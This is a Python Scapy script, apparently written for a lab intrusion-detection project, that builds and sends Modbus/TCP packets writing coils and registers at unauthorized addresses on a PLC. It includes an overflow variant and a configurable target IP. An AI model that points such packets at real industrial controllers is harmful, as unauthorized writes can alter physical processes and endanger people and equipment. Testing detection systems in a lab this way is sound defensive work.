#!/usr/bin/env python3
"""
============================================================================
Command Injection Attack Generator
============================================================================
Purpose: Generate Modbus/TCP write commands to UNAUTHORIZED addresses
         to test IDS command injection detection
Author: Noe S Setenta Jr
Usage: python cmd_inject.py -n 100
============================================================================
"""

from scapy.all import sendp, Ether, IP, TCP, Raw, conf
import struct
import time
import argparse
conf.iface = "Ethernet 2"

# Configuration
PLC_IP = "192.168.1.50"
PLC_PORT = 502
SOURCE_IP = "192.168.1.100"
SOURCE_PORT = 50000

COIL_AUTHORIZED = (0x0000, 0x00FF)
REG_AUTHORIZED  = (0x0000, 0x00FF)

UNAUTHORIZED_ADDRESSES = [
    0x0100, 0x0200, 0xFFFF, 0x1000, 0x0500,
]

def create_write_coil_packet(trans_id, address, value=0xFF00):
    eth = Ether(dst="12:34:56:78:90:12", src="11:22:33:44:55:66")
    ip  = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    mbap = struct.pack('>HHHB', trans_id, 0, 6, 0x01)
    pdu  = struct.pack('>BHH', 0x05, address, value)
    return eth / ip / tcp / Raw(load=mbap + pdu)

def create_write_register_packet(trans_id, address, value=0x1234):
    eth = Ether(dst="12:34:56:78:90:12", src="11:22:33:44:55:66")
    ip  = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    mbap = struct.pack('>HHHB', trans_id, 0, 6, 0x01)
    pdu  = struct.pack('>BHH', 0x06, address, value)
    return eth / ip / tcp / Raw(load=mbap + pdu)

def create_write_multiple_coils_packet(trans_id, address, quantity):
    eth = Ether(dst="12:34:56:78:90:12", src="11:22:33:44:55:66")
    ip  = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    byte_count = (quantity + 7) // 8
    values = b'\xFF' * byte_count
    pdu  = struct.pack('>BHHB', 0x0F, address, quantity, byte_count) + values
    mbap = struct.pack('>HHHB', trans_id, 0, 1 + len(pdu), 0x01)
    return eth / ip / tcp / Raw(load=mbap + pdu)

def run_n_attacks(num_packets, delay=0.5):
    """Send N attack packets cycling through attack types"""
    print("\n" + "="*70)
    print("COMMAND INJECTION ATTACK — CONTINUOUS MODE")
    print("="*70)
    print(f"Target    : {PLC_IP}:{PLC_PORT}")
    print(f"Packets   : {num_packets}")
    print(f"Delay     : {delay}s between packets")
    print("="*70 + "\n")

    # Cycle through these attack variants
    attack_types = [
        ("FC=05 Write Coil   addr=0x0200 (out of range)",
         lambda tid: create_write_coil_packet(tid, 0x0200)),
        ("FC=06 Write Reg    addr=0xFFFF (out of range)",
         lambda tid: create_write_register_packet(tid, 0xFFFF)),
        ("FC=05 Write Coil   addr=0x1000 (out of range)",
         lambda tid: create_write_coil_packet(tid, 0x1000)),
        ("FC=06 Write Reg    addr=0x0150 (out of range)",
         lambda tid: create_write_register_packet(tid, 0x0150)),
        ("FC=0F Multi Coils  addr=0x00F0 qty=32 (overflow)",
         lambda tid: create_write_multiple_coils_packet(tid, 0x00F0, 32)),
    ]

    for i in range(num_packets):
        label, build_fn = attack_types[i % len(attack_types)]
        pkt = build_fn(2000 + i)
        sendp(pkt, verbose=False)
        print(f"[{i+1:4d}/{num_packets}] {label}")
        if i < num_packets - 1:
            time.sleep(delay)

    print("\n" + "="*70)
    print(f"✓ Sent {num_packets} command injection attack packets")
    print("="*70)

def run_command_injection_suite():
    """Run the original 5-packet test suite"""
    print("\n" + "="*70)
    print("COMMAND INJECTION ATTACK SUITE")
    print("="*70)
    print(f"Target: {PLC_IP}:{PLC_PORT}")
    print("="*70)
    trans_id = 2000
    for addr in [0x0200, 0xFFFF]:
        print(f"\n[ATTACK] FC=05 Write Coil addr=0x{addr:04X}")
        sendp(create_write_coil_packet(trans_id, addr), verbose=False)
        print("  ✓ Sent")
        trans_id += 1
        time.sleep(0.5)
    for addr in [0x0150, 0x1000]:
        print(f"\n[ATTACK] FC=06 Write Reg addr=0x{addr:04X}")
        sendp(create_write_register_packet(trans_id, addr), verbose=False)
        print("  ✓ Sent")
        trans_id += 1
        time.sleep(0.5)
    print(f"\n[ATTACK] FC=0F Multi Coils overflow")
    sendp(create_write_multiple_coils_packet(trans_id, 0x00F0, 32), verbose=False)
    print("  ✓ Sent")
    print("\n" + "="*70)
    print("✓ Attack suite complete (5 packets)")
    print("="*70)

def main():
    global PLC_IP
    parser = argparse.ArgumentParser(description='Command Injection Attack Generator')
    parser.add_argument('-n', '--num-packets', type=int, default=None,
                        help='Number of attack packets to send (e.g. -n 100)')
    parser.add_argument('-d', '--delay', type=float, default=0.5,
                        help='Delay between packets in seconds (default: 0.5)')
    parser.add_argument('--addr', type=lambda x: int(x, 0),
                        help='Attack a specific address (hex, e.g. --addr 0xFFFF)')
    parser.add_argument('--overflow', action='store_true',
                        help='Send only the overflow attack packet')
    parser.add_argument('--target-ip', type=str, default=PLC_IP,
                        help=f'Target IP (default: {PLC_IP})')
    args = parser.parse_args()
    PLC_IP = args.target_ip

    print("\n⚠️  IMPORTANT: Before running:")
    print("   1. Set SW[0] = 0 on DE1-SoC (keeps alert LEDs visible)")
    print("   2. Run on HPS: ./hps_eth_bridge 1")
    print("   3. Press Enter to begin...")
    input()

    try:
        if args.overflow:
            print("[ATTACK] Overflow attack")
            sendp(create_write_multiple_coils_packet(3000, 0x00F0, 32), verbose=False)
            print("✓ Sent")
        elif args.addr:
            print(f"[ATTACK] FC=06 Write Reg addr=0x{args.addr:04X}")
            sendp(create_write_register_packet(3000, args.addr), verbose=False)
            print("✓ Sent")
        elif args.num_packets:
            run_n_attacks(args.num_packets, args.delay)
        else:
            run_command_injection_suite()
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
    except Exception as e:
        print(f"\n[!] Error: {e}")
        import traceback; traceback.print_exc()

if __name__ == "__main__":
    main()